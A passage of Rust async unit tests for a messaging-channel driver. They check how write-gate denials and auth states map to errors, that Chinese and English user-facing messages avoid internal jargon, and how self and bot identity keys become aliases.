                        | WriteGateReason::LiveTurnNonPrivateAudience
                        | WriteGateReason::DisclosureBlocked,
                        _,
                    ) => {
                        assert!(
                            matches!(mapped, ProviderError::Rejected(_)),
                            "expected Rejected for {reason:?}/{auth_state:?}, got {mapped:?}"
                        );
                    }
                }
            }
        }
        assert_eq!(seen_labels.len(), 24);
        assert_eq!(
            ChannelError::write_forbidden().code,
            ChannelErrorCode::WriteForbidden
        );
    }

    #[tokio::test]
    async fn check_writable_treats_degraded_as_transient_and_keeps_real_external_blocks() {
        use crate::fake::v2::{CapabilityProfile, FakeChannelDriver};
        use steve_channel_api::{AuthState, ChannelDriver, ChannelError, WritePolicy};

        let driver = FakeChannelDriver::new(CapabilityProfile::DelegatedUser);
        let base_hello = driver.hello().await.expect("hello");

        let mut degraded = base_hello.clone();
        degraded.auth_state = AuthState::Degraded;
        let degraded_err = check_writable(&degraded).unwrap_err();
        assert!(
            matches!(degraded_err, ProviderError::Deferred(_)),
            "AuthState::Degraded must be Deferred, got {degraded_err:?}"
        );
        let degraded_str = degraded_err.to_string();
        assert!(
            !degraded_str.contains("重新授权") && !degraded_str.contains("re-authorize"),
            "degraded error must not claim session_expired: {degraded_str}"
        );

        let mut locked = base_hello.clone();
        locked.auth_state = AuthState::Locked;
        assert!(matches!(
            check_writable(&locked),
            Err(ProviderError::Rejected(_))
        ));

        let mut auth_req = base_hello.clone();
        auth_req.auth_state = AuthState::AuthRequired;
        assert!(matches!(
            check_writable(&auth_req),
            Err(ProviderError::Auth(_))
        ));

        // S-1: non-Ready auth_state wins over WritePolicy::Forbidden so unready sessions never
        // record a 24h connection block.
        for unready in [
            AuthState::Degraded,
            AuthState::Locked,
            AuthState::AuthRequired,
        ] {
            let mut mixed = base_hello.clone();
            mixed.auth_state = unready;
            mixed.write_policy = WritePolicy::Forbidden;
            let err = check_writable(&mixed).unwrap_err();
            assert!(
                !matches!(err, ProviderError::Blocked(..)),
                "unready {unready:?} + WritePolicy::Forbidden must not be Blocked, got {err:?}"
            );
        }

        let mut forbidden_hello = base_hello;
        forbidden_hello.write_policy = WritePolicy::Forbidden;
        let policy_err = check_writable(&forbidden_hello).unwrap_err();
        match &policy_err {
            ProviderError::Blocked(BlockScope::Connection, msg) => {
                assert!(
                    msg.contains("session.write_policy=forbidden"),
                    "missing session.write_policy=forbidden tag: {msg}"
                );
            }
            other => {
                panic!("expected connection Blocked for WritePolicy::Forbidden, got {other:?}")
            }
        }

        let ext_err = map_write_err(ChannelError::write_forbidden());
        match ext_err {
            ProviderError::Blocked(BlockScope::Connection, msg) => {
                assert!(
                    msg.contains("write_forbidden (-32006)"),
                    "expected real external -32006 marker, got {msg}"
                );
            }
            other => {
                panic!("expected connection Blocked for external write_forbidden, got {other:?}")
            }
        }
    }

    #[tokio::test]
    async fn write_gate_and_degraded_user_copy_uses_plain_language_without_internal_terms() {
        use crate::fake::v2::{CapabilityProfile, FakeChannelDriver};
        use crate::outbound_v2::{WriteGateDenial, WriteGateReason};
        use steve_channel_api::{AuthState, ChannelDriver, ChannelError};

        let strip_tag = |msg: &str, label: &str| -> String {
            let tag = format!("[hub_write_gate {label}]");
            assert!(msg.ends_with(&tag), "missing trailing tag {tag}: {msg}");
            msg.strip_suffix(&tag).unwrap_or(msg).trim().to_string()
        };

        let zh_forbidden = [
            "Hub",
            "写策略",
            "外发披露",
            "发送拦截缓存期",
            "降级",
            "发送路径",
            "实时流式卡片",
            "本地发送策略",
            "auth_state=degraded",
            "audience_unresolvable",
            "archived",
            "left",
            "disbanded",
        ];
        let en_forbidden = [
            "hub",
            "local write gate",
            "write policy",
            "write path",
            "outbound disclosure",
            "send-block cache",
            "degraded",
            "reply_as_you",
            "delegated user mode",
            "store check",
            "live streaming card",
            "auth_state=degraded",
            "audience_unresolvable",
            "archived",
            "left",
            "disbanded",
        ];

        let check_copy = |denial: WriteGateDenial, check_plain: bool| {
            let label = denial.reason.as_label();
            let zh = steve_i18n::with(steve_i18n::ZH_CN, || denial.user_message());
            let zh_body = strip_tag(&zh, label);
            if check_plain {
                for bad in zh_forbidden {
                    assert!(
                        !zh_body.contains(bad),
                        "zh-CN copy for {label} contains forbidden term {bad:?}: {zh}"
                    );
                }
            }
            if denial.reason == WriteGateReason::MissingCap {
                assert!(
                    zh.contains("没有开启「msg.send_as_user」"),
                    "zh-CN MissingCap must keep recovery match phrase: {zh}"
                );
            }

            let en = steve_i18n::with(steve_i18n::EN, || denial.user_message());
            let en_body = strip_tag(&en, label);
            let en_lower = en_body.to_ascii_lowercase();
            if check_plain {
                for bad in en_forbidden {
                    assert!(
                        !en_lower.contains(bad),
                        "en copy for {label} contains forbidden term {bad:?}: {en}"
                    );
                }
            }
            (zh, en)
        };

        for reason in WriteGateReason::ALL {
            let auth_states: &[Option<AuthState>] = if reason == WriteGateReason::AuthNotReady {
                &[
                    Some(AuthState::Degraded),
                    Some(AuthState::Locked),
                    Some(AuthState::AuthRequired),
                ]
            } else {
                &[None]
            };
            for &auth_state in auth_states {
                let denial = WriteGateDenial {
                    reason,
                    detail: if reason == WriteGateReason::DisclosureBlocked {
                        "SecretProject".into()
                    } else {
                        "diagnostic detail".into()
                    },
                    missing_cap: (reason == WriteGateReason::MissingCap)
                        .then_some("msg.send_as_user"),
                    auth_state,
                    channel_error: Box::new(ChannelError::write_forbidden()),
                };
                check_copy(denial, true);
            }
        }

        for status in ["archived", "left", "disbanded", "paused"] {
            let denial = WriteGateDenial {
                reason: WriteGateReason::SpaceInactive,
                detail: status.into(),
                missing_cap: None,
                auth_state: None,
                channel_error: Box::new(ChannelError::write_forbidden()),
            };
            check_copy(denial, true);
        }

        let (zh_aud, en_aud) = check_copy(
            WriteGateDenial {
                reason: WriteGateReason::DisclosureBlocked,
                detail: "audience_unresolvable".into(),
                missing_cap: None,
                auth_state: None,
                channel_error: Box::new(ChannelError::write_forbidden()),
            },
            true,
        );
        assert!(
            !zh_aud.contains("敏感词") && zh_aud.contains("会被谁看到"),
            "zh-CN audience_unresolvable copy wrong: {zh_aud}"
        );
        assert!(
            !en_aud.to_ascii_lowercase().contains("sensitive")
                && en_aud.to_ascii_lowercase().contains("who will see"),
            "en audience_unresolvable copy wrong: {en_aud}"
        );

        let driver = FakeChannelDriver::new(CapabilityProfile::DelegatedUser);
        let mut degraded = driver.hello().await.expect("hello");
        degraded.auth_state = AuthState::Degraded;
        let degraded_err = check_writable(&degraded).unwrap_err().to_string();
        assert!(
            !degraded_err.contains("auth_state=degraded"),
            "check_writable(Degraded) must not expose auth_state=degraded: {degraded_err}"
        );

        // S-7: missing_permission must recognize `[hub_write_gate missing_cap]` in both zh-CN & en.
        let missing_cap = WriteGateDenial {
            reason: WriteGateReason::MissingCap,
            detail: "diagnostic detail".into(),
            missing_cap: Some("msg.send_as_user"),
            auth_state: None,
            channel_error: Box::new(ChannelError::write_forbidden()),
        };
        let zh_cap = steve_i18n::with(steve_i18n::ZH_CN, || missing_cap.user_message());
        let en_cap = steve_i18n::with(steve_i18n::EN, || missing_cap.user_message());
        assert!(
            crate::outbound::missing_permission(&zh_cap),
            "zh-CN MissingCap should match missing_permission: {zh_cap}"
        );
        assert!(
            crate::outbound::missing_permission(&en_cap),
            "en MissingCap should match missing_permission: {en_cap}"
        );
    }

    #[tokio::test]
    async fn self_identity_projects_structured_keys_for_self_and_bot() {
        use steve_channel_api::{IdentityKey, IdentityKeyKind, RealmId};

        use crate::fake::v2::{CapabilityProfile, FakeChannelDriver};

        let self_driver = FakeChannelDriver::new(CapabilityProfile::DelegatedUser);
        self_driver.set_realm(RealmId::from("lark-t42"));
        self_driver.set_self_principal(
            PrincipalRef::human("ou_self_1", "  ")
                .with_cross_app_key(IdentityKey::new(IdentityKeyKind::UnionId, "on_u_1"))
                .with_cross_app_key(IdentityKey::new(IdentityKeyKind::GlobalHandle, "g_1"))
                .with_cross_app_key(IdentityKey::new(IdentityKeyKind::TenantUserId, "tu_1"))
                .with_cross_app_key(IdentityKey::new(
                    IdentityKeyKind::Email,
                    "Owner.Name@Example.COM",
                ))
                .with_cross_app_key(IdentityKey::new(IdentityKeyKind::UnionId, "   ")),
        );
        let hello = self_driver.hello().await.expect("self hello");
        let self_info = ExtWs::new().self_identity(&hello);
        assert_eq!(self_info.handle, "lark-t42:id:ou_self_1");
        assert_eq!(self_info.display_name, "ou_self_1");
        assert_eq!(self_info.owner, Owner::Me);
        assert_eq!(self_info.kind, "personal");
        assert!(self_info.strict_identity_owner);
        assert_eq!(
            self_info.aliases,
            vec![
                (SYSTEM.to_string(), "lark-t42:stable:on_u_1".to_string()),
                (SYSTEM.to_string(), "lark-t42:stable:g_1".to_string()),
                (SYSTEM.to_string(), "lark-t42:stable:tu_1".to_string()),
                ("mail".to_string(), "owner.name@example.com".to_string()),
            ]
        );

        let bot_driver = FakeChannelDriver::new(CapabilityProfile::FullBot);
        let bot_hello = bot_driver.hello().await.expect("bot hello");
        let bot_info = ExtWs::bot().self_identity(&bot_hello);
        assert_eq!(bot_info.owner, Owner::Bot);
        assert_eq!(bot_info.kind, "app_bot");
        assert!(bot_info.strict_identity_owner);
    }
}
